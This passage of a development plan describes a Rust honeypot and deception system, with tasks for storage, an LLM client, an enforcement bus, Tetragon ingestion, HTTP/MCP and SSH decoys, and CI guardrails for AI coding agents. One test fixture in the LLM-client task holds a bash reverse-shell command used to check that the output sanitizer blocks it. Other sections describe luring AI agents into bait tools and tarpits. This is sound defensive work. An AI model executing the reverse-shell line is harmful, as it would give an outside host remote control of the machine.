Run: `cargo test -p haldir-ebpf-common && cargo clippy -p haldir-ebpf-common --all-targets -- -D warnings`
Expected: PASS, 0 warnings.

- [ ] **Step 5: Commit**

```bash
git add Cargo.toml crates/haldir-ebpf-common/ crates/haldir-ebpf/
git commit -m "feat(ebpf): add shared XDP ABI with allowlist precedence and Linux aya-ebpf XDP program"
```

---

### Task 7: `haldir-storage` Real SQLite WAL Persistence

**Files:**
- Create: `crates/haldir-storage/Cargo.toml`
- Create: `crates/haldir-storage/src/lib.rs`
- Create: `crates/haldir-storage/src/migrations.rs`
- Create: `crates/haldir-storage/src/store.rs`
- Modify: `Cargo.toml`
- Test: `crates/haldir-storage/tests/sqlite_wal_real.rs`

**Interfaces:**
- Consumes: `ActorState`, `RegisteredCanary`, `EnforcementCommand`, `AuditRecord`, `VfsDelta` from `haldir-core`
- Produces:
  - `SqliteStore::open(path: &Path) -> Result<Self, StorageError>` (enables `WAL`, `synchronous = NORMAL`, `foreign_keys = ON`, `busy_timeout = 5000`, runs idempotent migrations, spawns single serialized writer thread to guarantee zero `SQLITE_BUSY` drops)
  - `SqliteStore::upsert_actor(&self, actor: &ActorState) -> Result<(), StorageError>`
  - `SqliteStore::get_actor(&self, key: &ActorKey) -> Result<Option<ActorState>, StorageError>`
  - `SqliteStore::record_trip_and_enqueue_atomic(&self, trip: &CanaryTripRecord, cmds: &[EnforcementCommand], audit: &AuditRecord) -> Result<(), StorageError>`
  - `SqliteStore::claim_pending_outbox(&self, now_ms: u64, limit: usize) -> Result<Vec<OutboxRow>, StorageError>`
  - `SqliteStore::ack_outbox(&self, id: i64) -> Result<(), StorageError>` / `nack_outbox(&self, id: i64, next_attempt_ms: u64, max_attempts: u32, err: &str) -> Result<(), StorageError>`
  - `SqliteStore::save_vfs_overlay(&self, session_id: &str, deltas: &[VfsDelta]) -> Result<(), StorageError>` / `load_vfs_overlay(&self, session_id: &str) -> Result<Vec<VfsDelta>, StorageError>`
  - `SqliteStore::save_canary(&self, c: &RegisteredCanary)` / `load_active_canaries(&self)` / `revoke_canary(&self, id: CanaryId)`
  - `SqliteStore::prune_expired(&self, cutoff_ms: u64) -> Result<PruneStats, StorageError>`

- [ ] **Step 1: Write failing zero-mock tests in `crates/haldir-storage/tests/sqlite_wal_real.rs`**

Using real `tempfile::TempDir` SQLite files:
- `test_atomic_trip_outbox_idempotency_and_restart_recovery`: write trip + outbox + audit, drop `SqliteStore`, reopen same file, verify identical pending outbox row survives crash/restart and duplicate `idempotency_key` is deduplicated (`INSERT OR IGNORE`). *(Review Focus #4)*
- `test_64_concurrent_writers_no_sqlite_busy_or_lost_rows`: spawn 64 concurrent tasks recording trips, VFS overlays, and claiming/acking outbox rows; assert exact 64 audit rows and 64 outbox rows with zero errors. *(Review Focus #4)*
- `test_vfs_overlay_roundtrip_and_ttl_pruning`: verify VFS deltas persist across reopen and `prune_expired` removes old delivered outbox/audit rows while preserving active un-delivered outbox rows.

- [ ] **Step 2: Run tests to verify failure**

Run: `cargo test -p haldir-storage`
Expected: FAIL with missing crate.

- [ ] **Step 3: Implement `migrations.rs` and `store.rs`**

Use `rusqlite` with `bundled` feature. Keep a dedicated `std::thread` writer receiving typed commands over `std::sync::mpsc` / `tokio::sync::oneshot` reply channels so concurrent async tasks never contend on SQLite write locks.

- [ ] **Step 4: Run tests and clippy**

Run: `cargo test -p haldir-storage && cargo clippy -p haldir-storage --all-targets -- -D warnings`
Expected: PASS, 0 warnings.

- [ ] **Step 5: Commit**

```bash
git add Cargo.toml crates/haldir-storage/
git commit -m "feat(storage): add real SQLite WAL store with transactional outbox and crash-safe recovery"
```

---

### Task 8: `haldir-llm` Pluggable OpenAI-Compatible Client & Circuit Breaker

**Files:**
- Create: `crates/haldir-llm/Cargo.toml`
- Create: `crates/haldir-llm/src/lib.rs`
- Create: `crates/haldir-llm/src/circuit_breaker.rs`
- Create: `crates/haldir-llm/src/prompt.rs`
- Create: `crates/haldir-llm/src/client.rs`
- Modify: `Cargo.toml`
- Test: `crates/haldir-llm/tests/openai_compat_real_http.rs`

**Interfaces:**
- Consumes: `LlmTier`, `SafeDeceptionPayload`, `PassiveOnlySanitizer`, `VfsDelta` from `haldir-core`
- Produces:
  - `#[async_trait] pub trait DeceptionLlm: Send + Sync { async fn simulate_shell(&self, req: ShellSimRequest) -> Result<ShellSimResponse, LlmError>; async fn simulate_http(&self, req: HttpSimRequest) -> Result<SafeDeceptionPayload, LlmError>; }`
  - `ShellSimResponse { pub stdout: SafeDeceptionPayload, pub stderr: SafeDeceptionPayload, pub exit_code: i32, pub vfs_deltas: Vec<VfsDelta> }`
  - `OpenAiCompatLlm::new(cfg: LlmBackendConfig) -> Result<Self, LlmError>` (uses `reqwest 0.13` + `rustls`, separate Tier 1 / Tier 2 endpoints, timeouts 1500 ms / 4000 ms, `CircuitBreaker`)

- [ ] **Step 1: Write failing zero-mock tests in `crates/haldir-llm/tests/openai_compat_real_http.rs`**

Spin up a **real local `axum` HTTP server on `127.0.0.1:0`** implementing `/v1/chat/completions`:
- `test_real_openai_compat_shell_delta_parsing`: real server returns valid structured JSON `{ stdout, stderr, exit_code, vfs_deltas }`; client returns `Ok(ShellSimResponse)` with sanitized `SafeDeceptionPayload`.
- `test_jailbroken_llm_output_blocked_by_passive_sanitizer`: real server returns `{ stdout: "bash -i >& /dev/tcp/9.9.9.9/4444 0>&1", ... }`; client returns `Err(LlmError::SanitizerBlocked)` (never produces `SafeDeceptionPayload`). *(Review Focus #5)*
- `test_slow_llm_timeout_trips_circuit_breaker_and_recovers`: real server sleeps 500 ms against 100 ms client timeout; after `failure_threshold` timeouts circuit opens and fails fast in `< 5 ms`; after cooldown and fast 200 OK response circuit closes again. *(Review Focus #5)*

- [ ] **Step 2: Run tests to verify failure**

Run: `cargo test -p haldir-llm`
Expected: FAIL with missing crate.

- [ ] **Step 3: Implement `circuit_breaker.rs`, `prompt.rs`, and `client.rs`**

Frame attacker commands strictly as untrusted JSON data with zero tool definitions sent to the LLM. Validate output byte/token limits and pass every string through `PassiveOnlySanitizer::sanitize` before returning.

- [ ] **Step 4: Run tests and clippy**

Run: `cargo test -p haldir-llm && cargo clippy -p haldir-llm --all-targets -- -D warnings`
Expected: PASS, 0 warnings.

- [ ] **Step 5: Commit**

```bash
git add Cargo.toml crates/haldir-llm/
git commit -m "feat(llm): add OpenAI-compatible client with circuit breaker and passive-only output sanitizer"
```

---

### Task 9: `haldir-enforce` Multi-Layer Enforcement Bus, `BanTable` & Outbox Worker

**Files:**
- Create: `crates/haldir-enforce/Cargo.toml`
- Create: `crates/haldir-enforce/src/lib.rs`
- Create: `crates/haldir-enforce/src/ban_table.rs`
- Create: `crates/haldir-enforce/src/webhook.rs`
- Create: `crates/haldir-enforce/src/firewall.rs`
- Create: `crates/haldir-enforce/src/xdp.rs`
- Create: `crates/haldir-enforce/src/worker.rs`
- Modify: `Cargo.toml`
- Test: `crates/haldir-enforce/tests/enforcement_outbox_real.rs`

**Interfaces:**
- Consumes: `ActorKey`, `CanaryId`, `EnforcementAction`, `EnforcementCommand`, `SqliteStore`, `haldir_ebpf_common`
- Produces:
  - `BanTable::new(allowlist: Vec<IpNet>) -> Self` (backed by `arc-swap` for O(1) lock-free reads)
  - `BanTable::check(&self, actor: &ActorKey, credential_hash: Option<[u8; 32]>, now_ms: u64) -> BanVerdict::{Allow, Drop, Tarpit}` (always checks allowlist FIRST!)
  - `BanTable::apply(&self, cmd: &EnforcementCommand, now_ms: u64)`
  - `#[async_trait] pub trait Enforcer: Send + Sync { fn name(&self) -> &'static str; async fn execute(&self, cmd: &EnforcementCommand) -> Result<(), EnforceError>; }`
  - `LocalBanEnforcer`, `WebhookEnforcer` (`X-Haldir-Signature-256` + `Idempotency-Key`), `FirewallCommandEnforcer` (`nftables`/`pf`, typed `IpAddr` argv, skips `TarpitIp`!), `AuditOnlyEnforcer`, `#[cfg(all(target_os = "linux", feature = "ebpf"))] EbpfXdpEnforcer`
  - `OutboxWorker::new(store, enforcers, backoff_cfg)` with `run_once(&self, now_ms: u64)` and `run_until_shutdown(self, shutdown_rx)`

- [ ] **Step 1: Write failing zero-mock tests in `crates/haldir-enforce/tests/enforcement_outbox_real.rs`**

Assert:
- `test_ban_table_allowlist_precedence_and_ttl_expiry`: inserting `DropIp` for allowlisted IP still returns `BanVerdict::Allow`; non-allowlisted `TarpitIp` returns `BanVerdict::Tarpit` until `expires_at`, then `Allow`; `RevokeCredential` blocks matching `credential_hash` from ANY IP. *(Review Focus #3)*
- `test_firewall_driver_argv_never_uses_shell_and_skips_tarpit`: `FirewallCommandEnforcer::build_args` produces exact `["add", "element", "inet", "haldir", "blocked_v4", "{ 203.0.113.5 timeout 600s }"]` for `DropIp` and returns `None` (no-op) for `TarpitIp` and allowlisted IPs. *(Review Focus #3)*
- `test_webhook_real_hmac_and_outage_recovery`: bind real `axum` webhook receiver on ephemeral port; verify `X-Haldir-Signature-256` matches HMAC-SHA256 of raw body; shut down receiver, enqueue command in real SQLite outbox, run worker (records nack/backoff), restart real receiver on **exact same port**, advance backoff, run worker → receiver captures valid HMAC payload with identical `Idempotency-Key` and outbox marks row delivered.

- [ ] **Step 2: Run tests to verify failure**

Run: `cargo test -p haldir-enforce`
Expected: FAIL with missing crate.

- [ ] **Step 3: Implement `ban_table.rs`, `webhook.rs`, `firewall.rs`, `xdp.rs`, and `worker.rs`**

Guard `xdp.rs` Aya map loader behind `#[cfg(all(target_os = "linux", feature = "ebpf"))]` while keeping map-sync decision logic cleanly testable everywhere via `haldir-ebpf-common`.

- [ ] **Step 4: Run tests and clippy**

Run: `cargo test -p haldir-enforce && cargo clippy -p haldir-enforce --all-targets -- -D warnings`
Expected: PASS, 0 warnings.

- [ ] **Step 5: Commit**

```bash
git add Cargo.toml crates/haldir-enforce/
git commit -m "feat(enforce): add BanTable, HMAC webhook, nftables/pf, Linux Aya XDP driver, and outbox worker"
```

---

### Task 10: `haldir-tetragon` Cilium Tetragon Ingestor & `TracingPolicy` Templates

**Files:**
- Create: `crates/haldir-tetragon/Cargo.toml`
- Create: `crates/haldir-tetragon/build.rs`
- Create: `crates/haldir-tetragon/proto/tetragon.proto` (minimal subset matching Cilium Tetragon `tetragon.FineGuidanceSensors/GetEvents` wire schema)
- Create: `crates/haldir-tetragon/src/lib.rs`
- Create: `crates/haldir-tetragon/src/mapper.rs`
- Create: `crates/haldir-tetragon/src/json_stream.rs`
- Create: `crates/haldir-tetragon/src/grpc_stream.rs`
- Create: `deploy/tetragon/canary-monitor.yaml`
- Create: `deploy/tetragon/canary-sigkill.yaml`
- Modify: `Cargo.toml`
- Test: `crates/haldir-tetragon/tests/tetragon_stream_real.rs`

**Interfaces:**
- Consumes: `ActorKey`, `Observation::KernelCanaryTripped`, `evaluate`, `SqliteStore`, `BanTable`
- Produces:
  - `TetragonFilterConfig { canary_path_prefixes: Vec<String>, sigkill_policies: Vec<String> }`
  - `map_json_event(line: &str, cfg: &TetragonFilterConfig) -> Result<Option<Observation>, TetragonError>`
  - `JsonStreamIngestor::tail_file(path, cfg, sink)` and `JsonStreamIngestor::read_async_reader(reader, cfg, sink)`
  - `GrpcStreamIngestor::connect_and_stream(endpoint: String, cfg: TetragonFilterConfig, sink)` (via `tonic 0.14`)

- [ ] **Step 1: Write failing zero-mock tests in `crates/haldir-tetragon/tests/tetragon_stream_real.rs`**

Assert:
- `test_real_tetragon_json_file_sigkill_correlates_to_workload_isolation`: write authentic Tetragon JSON `process_kprobe` event (pod `payments-api-7f8b`, namespace `prod`, arg `/etc/haldir-canary/aws_creds`, action `KPROBE_ACTION_SIGKILL`) to a real temp file; `JsonStreamIngestor` streams it into `haldir-core` → `SqliteStore` outbox contains `EnforcementAction::IsolateWorkload` and ZERO external `DropIp` commands.
- `test_real_tetragon_network_kprobe_correlates_to_ip_drop`: authentic Tetragon socket connect event carrying remote peer IP `198.51.100.77` produces `EnforcementAction::DropIp { ip: 198.51.100.77 }`.
- `test_real_tonic_grpc_tetragon_stream_e2e`: start a real local `tonic` gRPC server implementing `FineGuidanceSensors::GetEvents` on `127.0.0.1:0`, stream 2 events (1 benign process exec ignored, 1 canary file `Sigkill` captured), verify `GrpcStreamIngestor` feeds the exact `KernelCanaryTripped` observation into `BanTable` + SQLite outbox.

- [ ] **Step 2: Run tests to verify failure**

Run: `cargo test -p haldir-tetragon`
Expected: FAIL with missing crate.

- [ ] **Step 3: Implement `haldir-tetragon` and create `deploy/tetragon/*.yaml`**

Use `protox = "0.10"` (pure Rust protobuf compiler) + `tonic-prost-build` in `build.rs` via `compile_fds` so `haldir-tetragon` builds with **zero external `protoc` binary requirement** on macOS, Linux, and CI. Write valid Kubernetes `cilium.io/v1alpha1` `TracingPolicy` manifests hooking `security_file_open` for `/etc/haldir-canary` (one `monitor-only`, one with `matchActions: [{ action: Sigkill }]`).

- [ ] **Step 4: Run tests and clippy**

Run: `cargo test -p haldir-tetragon && cargo clippy -p haldir-tetragon --all-targets -- -D warnings`
Expected: PASS, 0 warnings.

- [ ] **Step 5: Commit**

```bash
git add Cargo.toml crates/haldir-tetragon/ deploy/tetragon/
git commit -m "feat(tetragon): add Cilium Tetragon JSON/gRPC ingestor and TracingPolicy templates"
```

---

### Task 11: `haldir-http` Dual-Mode HTTP/API/MCP Surface, `/_haldir/check` & `PROXY protocol v2`

**Files:**
- Create: `crates/haldir-http/Cargo.toml`
- Create: `crates/haldir-http/src/lib.rs`
- Create: `crates/haldir-http/src/auth_check.rs`
- Create: `crates/haldir-http/src/inline_proxy.rs`
- Create: `crates/haldir-http/src/standalone.rs`
- Create: `crates/haldir-http/src/mcp.rs`
- Create: `crates/haldir-http/src/tarpit_stream.rs`
- Create: `deploy/proxies/{Caddyfile,nginx.conf,traefik.yml,haproxy.cfg,envoy.yaml,k8s-ingress.yaml}`
- Modify: `Cargo.toml`
- Test: `crates/haldir-http/tests/http_mcp_proxy_real.rs`

**Interfaces:**
- Consumes: `haldir-core` (all modules, including `parse_proxy_v2_header`), `SqliteStore`, `BanTable`, `DeceptionLlm`
- Produces:
  - `HaldirHttpServer::bind(cfg: HttpServerConfig, deps: HttpDeps) -> Result<Self, HttpError>` exposing `local_addr()`, `admin_addr()`, and `serve(shutdown_rx)`
  - Endpoints:
    - Admin/Sidecar listener: `GET|POST|ANY /_haldir/check` (`forward_auth`/`auth_request`/`ext_authz`), `POST /_haldir/ingest/canary-trip` (HMAC-authenticated), `GET /metrics`
    - Standalone listener: realistic Web/OpenAPI/`.env`/`.git` decoys, MCP Streamable HTTP (`POST/GET/DELETE /mcp` with `Mcp-Session-Id`) + legacy MCP HTTP+SSE (`GET /sse`, `POST /messages`) advertising `McpBaitTool`, Cognitive Tarpit web maze (`tarpit_permits` bulkhead)
    - Inline listener: fail-open reverse proxy (`inline_proxy_permits` bulkhead, `inline_decision_timeout_ms` = 10 ms, transparent MCP pass-through per Option A, optional invisible HTML/header canary injection on configured web routes, `BanTable` sub-ms enforcement)

- [ ] **Step 1: Write failing zero-mock tests in `crates/haldir-http/tests/http_mcp_proxy_real.rs`**

Using real `127.0.0.1:0` TCP listeners & `reqwest`:
- `test_inline_proxy_benign_passthrough_and_tarpit_bulkhead_isolation`: real `axum` upstream behind `haldir-http` inline proxy; hold 200 concurrent slow tarpit connections saturating `tarpit_permits = 32`; assert benign `reqwest` client STILL gets `200 OK` from real upstream in `< 50 ms`!
- `test_inline_proxy_transparent_mcp_passthrough`: real upstream MCP endpoint behind inline proxy streams SSE/JSON-RPC untouched (Option A — zero rewriting!).
- `test_forward_auth_check_allow_block_tarpit_and_spoof_rejection`: send Caddy/Nginx-style `/_haldir/check` requests with `X-Forwarded-Uri` & `X-Forwarded-For`; verify benign returns `200` + `X-Haldir-Decision: allow`, canary URI returns `403` + `X-Haldir-Decision: block`, semantic canary returns `X-Haldir-Action: tarpit`, and spoofed `X-Forwarded-For` from untrusted peer is ignored. *(Review Focus #2)*
- `test_proxy_v2_real_tcp_framing_and_truncated_rejection`: send real binary PROXY protocol v2 header over loopback TCP claiming client `203.0.113.42` from trusted `127.0.0.1` → decoded IP is `203.0.113.42`; send truncated 7-byte garbage preamble → rejected cleanly within timeout without hanging. *(Review Focus #2)*
- `test_standalone_mcp_streamable_http_and_legacy_sse_bait_tools`: call `initialize` + `tools/list` + `tools/call` on bait tool via **both** `POST /mcp` (Streamable HTTP) and `GET /sse` + `POST /messages` (legacy HTTP+SSE); verify canary trip recorded in real SQLite and cognitive tarpit response passes `SafeDeceptionPayload`.
- `test_external_canary_ingest_endpoint`: send HMAC-signed `POST /_haldir/ingest/canary-trip` for an AWS `AKIA...` canary; verify immediate `BanTable` revocation + outbox enqueue.

- [ ] **Step 2: Run tests to verify failure**

Run: `cargo test -p haldir-http`
Expected: FAIL with missing crate.

- [ ] **Step 3: Implement `haldir-http` modules and `deploy/proxies/*` configs**

Enforce strict `inline_proxy_permits` vs `tarpit_permits` `tokio::sync::Semaphore` separation. Ensure every fail-open branch logs a structured warning and increments `haldir_inline_fail_open_total`. Ship copy-pasteable configs for Caddy, Nginx, Traefik, HAProxy, Envoy, and Kubernetes NGINX Ingress in `deploy/proxies/`.

- [ ] **Step 4: Run tests and clippy**

Run: `cargo test -p haldir-http && cargo clippy -p haldir-http --all-targets -- -D warnings`
Expected: PASS, 0 warnings.

- [ ] **Step 5: Commit**

```bash
git add Cargo.toml crates/haldir-http/ deploy/proxies/
git commit -m "feat(http): add dual-mode HTTP/API/MCP surface, universal forward_auth sidecar, and PROXY v2"
```

---

### Task 12: `haldir-ssh` Stateful SSH Honeypot & Slow-Banner Tarpit

**Files:**
- Create: `crates/haldir-ssh/Cargo.toml`
- Create: `crates/haldir-ssh/src/lib.rs`
- Create: `crates/haldir-ssh/src/server.rs`
- Create: `crates/haldir-ssh/src/session.rs`
- Create: `crates/haldir-ssh/src/tarpit.rs`
- Modify: `Cargo.toml`
- Test: `crates/haldir-ssh/tests/ssh_honeypot_real.rs`

**Interfaces:**
- Consumes: `haldir-core` (`VirtualFs`, `evaluate`, `CanaryEngine`, `CostRouter`, `parse_proxy_v2_header`), `SqliteStore`, `BanTable`, `DeceptionLlm`
- Produces:
  - `HaldirSshServer::bind(cfg: SshServerConfig, deps: SshDeps) -> Result<Self, SshError>` exposing `local_addr()` and `serve(shutdown_rx)`

- [ ] **Step 1: Write failing zero-mock tests in `crates/haldir-ssh/tests/ssh_honeypot_real.rs`**

Using a **real `russh::client`** connecting over loopback TCP to `haldir-ssh`:
- `test_real_ssh_auth_realism_and_vfs_persistence`: first arbitrary password attempt is rejected realistically (when `reject_first_n = 1`), second attempt succeeds; client executes `mkdir /tmp/loot && echo pwned > /tmp/loot/flag && cat /tmp/loot/flag`, receives `"pwned\n"`; reconnects in a second session for same actor and verifies `/tmp/loot/flag` persisted in real SQLite `vfs_overlays`.
- `test_real_ssh_pubkey_canary_and_env_read_triggers_enforcement`: client authenticates with a registered SSH pubkey canary (or reads `/srv/app/.env` and replays its `AKIA...`/semantic token); verifies `BanTable` entry + SQLite outbox row.
- `test_real_ssh_slow_banner_tarpit_bulkhead`: blocked scanner receives slow valid SSH pre-banner drip lines bounded by `ssh_tarpit_permits` without stalling normal SSH sessions.

- [ ] **Step 2: Run tests to verify failure**

Run: `cargo test -p haldir-ssh`
Expected: FAIL with missing crate.

- [ ] **Step 3: Implement `haldir-ssh`**

Persist Ed25519 host key in data dir (`russh::keys`), support both interactive PTY shell and `exec` channels, route builtins through `VirtualFs::execute_builtin` (Tier 0) and novel commands through `CostRouter` → `DeceptionLlm::simulate_shell` (Tier 1/2) applying validated `VfsDelta`s.

- [ ] **Step 4: Run tests and clippy**

Run: `cargo test -p haldir-ssh && cargo clippy -p haldir-ssh --all-targets -- -D warnings`
Expected: PASS, 0 warnings.

- [ ] **Step 5: Commit**

```bash
git add Cargo.toml crates/haldir-ssh/
git commit -m "feat(ssh): add stateful russh honeypot with VFS persistence and slow-banner tarpit"
```

---

### Task 13: `haldir-sim` Deterministic Simulation Testing (DST) & Honeyval Benchmark

**Files:**
- Create: `crates/haldir-sim/Cargo.toml`
- Create: `crates/haldir-sim/src/lib.rs`
- Create: `crates/haldir-sim/src/clock.rs`
- Create: `crates/haldir-sim/src/actors.rs`
- Create: `crates/haldir-sim/src/oracle.rs`
- Create: `crates/haldir-sim/src/world.rs`
- Create: `crates/haldir-sim/src/honeyval.rs`
- Modify: `Cargo.toml`
- Test: `crates/haldir-sim/tests/dst_chaos.rs`

**Interfaces:**
- Consumes: `haldir-core` (real production state machines), `SqliteStore` (real SQLite WAL in per-seed temp dir), `BanTable`
- Produces:
  - `SimConfig { seed: u64, ticks: u64, mode: DeploymentMode, chaos: ChaosConfig }`
  - `run_simulation(cfg: SimConfig) -> Result<SimReport, InvariantViolation>` (100% deterministic for identical `seed`)
  - `run_multi_seed(start_seed: u64, count: u64, ticks: u64) -> Result<MultiSeedSummary, InvariantViolation>`
  - `run_honeyval_benchmark(seed: u64) -> HoneyvalReport { ai_vs_human_f1, ai_steps_drained, tier0_cost_savings_pct, benign_fp_rate }`

- [ ] **Step 1: Write failing tests in `crates/haldir-sim/tests/dst_chaos.rs`**

Assert:
- `test_dst_200_seeds_inline_and_standalone_zero_invariant_violations`: runs 100 Inline seeds + 100 Standalone seeds (each 1,000 ticks) with mixed populations (benign users, allowlisted admins, high-rate scanners, interactive human attackers, ReAct AI agents, honeypot-aware AI agents with suspicion scoring) + chaos faults (latency spikes, packet drops, LLM timeouts/500s, enforcer outages/recoveries, mid-run simulated restart reloading real SQLite WAL). Asserts `Ok` with `benign_false_positives == 0`, `allowlist_violations == 0`, `budget_violations == 0`, `passive_violations == 0`, and `undelivered_outbox_after_recovery == 0`.
- `test_dst_reproducibility_bit_for_bit`: running `seed = 4242` twice produces identical `SimReport` hashes/counters.
- `test_honeyval_benchmark_metrics`: `run_honeyval_benchmark(7)` achieves `benign_fp_rate == 0.0`, `ai_vs_human_f1 >= 0.85`, `tier0_cost_savings_pct >= 70.0`, and `ai_steps_drained > 0`.

- [ ] **Step 2: Run tests to verify failure**

Run: `cargo test -p haldir-sim`
Expected: FAIL with missing crate.

- [ ] **Step 3: Implement `haldir-sim`**

Drive everything from a single deterministic `BinaryHeap<SimEvent>` ordered by `(VirtualTimestamp, seq)` + `ChaCha8Rng::seed_from_u64(seed)`. Assert `InvariantOracle::check_all` after every tick and print exact failing `seed`, `tick`, and state diff on violation.

- [ ] **Step 4: Run tests and clippy**

Run: `cargo test -p haldir-sim && cargo clippy -p haldir-sim --all-targets -- -D warnings`
Expected: PASS, 0 warnings.

- [ ] **Step 5: Commit**

```bash
git add Cargo.toml crates/haldir-sim/
git commit -m "feat(sim): add Deterministic Simulation Testing (DST) engine and Honeyval benchmark"
```

---

### Task 14: `haldir-cli` Binary, Metrics, Example Config & Full-Stack Zero-Mock E2E Suite

**Files:**
- Create: `crates/haldir-cli/Cargo.toml`
- Create: `crates/haldir-cli/src/main.rs`
- Create: `haldir.example.toml`
- Create: `crates/haldir-cli/tests/e2e_full_stack.rs`
- Modify: `Cargo.toml`

**Interfaces:**
- Consumes: All workspace crates (`haldir-core`, `haldir-storage`, `haldir-llm`, `haldir-enforce`, `haldir-tetragon`, `haldir-http`, `haldir-ssh`, `haldir-sim`)
- Produces:
  - `haldir` binary subcommands:
    - `haldir run --config <path>`
    - `haldir validate-config --config <path>`
    - `haldir canary generate --kind <route|aws-key|bearer|api-key|mcp-tool|semantic> --config <path>`
    - `haldir canary revoke --id <hex> --config <path>`
    - `haldir sim --seeds <N> --ticks <M> [--seed <S>]`
    - `haldir eval [--seed <S>]`
  - Prometheus `/metrics` strictly bound to admin listener (`127.0.0.1` default) + structured JSONL audit log via `tracing-subscriber`.

- [ ] **Step 1: Write failing full-stack E2E tests in `crates/haldir-cli/tests/e2e_full_stack.rs`**

Spin up the real wired stack (HTTP inline/standalone + `/_haldir/check` + SSH + SQLite WAL + real local OpenAI-compat HTTP server + real local HMAC webhook receiver + real Tetragon JSON pipe) with ZERO mocks:
- `test_e2e_cli_validate_config_and_canary_lifecycle`: invokes `haldir validate-config` on `haldir.example.toml` (exit 0) and `haldir canary generate --kind aws-key` → persists in real SQLite → `haldir canary revoke` revokes it.
- `test_e2e_full_attack_chain_ai_human_tetragon_and_restart`: runs benign user (stays 200), AI agent following semantic canary + MCP bait tool (classified `AiAgent`, diverted to tarpit, webhook delivered with HMAC), SSH attacker mutating VFS + tripping `.env` canary, Tetragon JSON `Sigkill` isolating workload, restarts stack against same SQLite WAL verifying outbox & VFS survival, scrapes `/metrics` confirming real Prometheus counters. *(Review Focus #4)*

- [ ] **Step 2: Run tests to verify failure**

Run: `cargo test -p haldir-cli --test e2e_full_stack`
Expected: FAIL with missing `haldir-cli` / test harness.

- [ ] **Step 3: Implement `crates/haldir-cli/src/main.rs` and `haldir.example.toml`**

Load secrets via `*_env` / `*_file` fields (never log secrets), wire graceful `SIGINT`/`SIGTERM` shutdown flushing SQLite WAL and draining outbox cleanly.

- [ ] **Step 4: Run full workspace tests, CLI smoke runs, and clippy**

Run: `cargo test --workspace && cargo clippy --workspace --all-targets -- -D warnings && cargo run -p haldir-cli -- sim --seeds 50 --ticks 500 && cargo run -p haldir-cli -- eval`
Expected: All unit, proptest, DST, and Zero-Mock E2E tests PASS, 0 clippy warnings.

- [ ] **Step 5: Commit**

```bash
git add Cargo.toml crates/haldir-cli/ haldir.example.toml
git commit -m "feat(cli): wire haldir binary, observability, example config, and full-stack zero-mock E2E suite"
```

---

### Task 15: CI Pipeline, Formal Verification & AI-Agent Harness, Dockerfile & Documentation

**Files:**
- Create: `.github/workflows/ci.yml`
- Create: `Dockerfile`
- Create: `scripts/check-agent-invariants.sh`
- Create: `scripts/verify-all.sh`
- Create: `AGENTS.md`
- Create: `CLAUDE.md`
- Modify: `README.md`

**Interfaces:**
- Consumes: Entire workspace, `scripts/verify-tla.sh`, `deploy/proxies/*`, `deploy/tetragon/*`
- Produces: Reproducible local & CI verification gate (macOS + Linux tests, Clippy, DST 500-seed sweep, TLA+ TLC check, Kani proof job, Linux `haldir-ebpf` build check), complete **AI-Agent Engineering Harness** (`AGENTS.md`, `CLAUDE.md`, mechanical guardrail script `scripts/check-agent-invariants.sh`), minimal container build, and production README.

- [ ] **Step 1: Create AI-Agent Harness (`AGENTS.md`, `CLAUDE.md`, `scripts/check-agent-invariants.sh`)**

Write `AGENTS.md` (with `CLAUDE.md` referencing `AGENTS.md` as single source of truth) encoding exact operating instructions for autonomous AI developers:
- Hard invariants & prohibitions (Zero Mocks—forbid `mockall`/`mockito`/`wiremock`; Strictly Passive Legal Boundary—never bypass `PassiveOnlySanitizer`/`SafeDeceptionPayload`; Sans-IO purity in `haldir-core`—zero `tokio`/`net`/`SystemTime::now()`; zero `unsafe` in userspace; zero `unwrap`/`expect`/`panic` in library code; never weaken TLA+/Kani/DST invariants).
- Exact crate DAG and ownership map, SHA-256 Git repo conventions, and formal-first change playbook (update TLA+ spec first for state/safety changes → add failing Zero-Mock/DST/Kani test → implement → run `./scripts/verify-all.sh`).
Write executable `scripts/check-agent-invariants.sh` that mechanically fails if: (a) `mockall`/`mockito`/`wiremock` appear in any `Cargo.toml`, (b) `haldir-core` depends on `tokio`/`hyper`/`reqwest`/`rusqlite` or calls `SystemTime::now()`, (c) any userspace library crate drops `deny(clippy::unwrap_used, clippy::expect_used, clippy::panic)`, or (d) `SafeDeceptionPayload(` is constructed outside `crates/haldir-core/src/tarpit.rs`.

- [ ] **Step 2: Create `.github/workflows/ci.yml`, `Dockerfile`, `scripts/verify-all.sh`, and polished `README.md`**

`scripts/verify-all.sh` runs `scripts/check-agent-invariants.sh`, `cargo clippy --workspace --all-targets -- -D warnings`, `cargo test --workspace`, `./scripts/verify-tla.sh`, Kani proofs (when `cargo kani` or Docker Kani is available), `haldir sim --seeds 200 --ticks 1000`, and `haldir eval`.
`ci.yml` jobs:
1. `agent-invariants-and-rust` (matrix: `ubuntu-latest`, `macos-latest`): `./scripts/check-agent-invariants.sh`, `cargo clippy --workspace --all-targets -- -D warnings`, `cargo test --workspace`, `cargo run -p haldir-cli -- sim --seeds 500 --ticks 1000`, `cargo run -p haldir-cli -- eval`.
2. `formal-tla` (`ubuntu-latest`): `./scripts/verify-tla.sh`.
3. `formal-kani` (`ubuntu-latest`): install `kani-verifier` and run `cargo kani -p haldir-core` + `cargo kani -p haldir-ebpf-common`.
4. `linux-ebpf-check` (`ubuntu-latest`): install nightly + `bpf-linker` and verify `haldir-ebpf` builds for `bpfel-unknown-none` and `haldir-enforce --features ebpf` compiles cleanly.

- [ ] **Step 3: Run full local verification script**

Run: `./scripts/verify-all.sh`
Expected: Agent guardrails pass, Clippy clean, all workspace unit/proptest/DST/Zero-Mock E2E tests PASS, TLA+ TLC models verified with 0 errors, `haldir eval` prints benchmark report with `0.0%` benign FP rate.

- [ ] **Step 4: Commit**

```bash
git add .github/workflows/ci.yml Dockerfile scripts/check-agent-invariants.sh scripts/verify-all.sh AGENTS.md CLAUDE.md README.md
git commit -m "chore(harness): add AI-agent engineering harness, mechanical invariant guardrails, CI, Dockerfile, and docs"
```

---

## Self-Review Notes

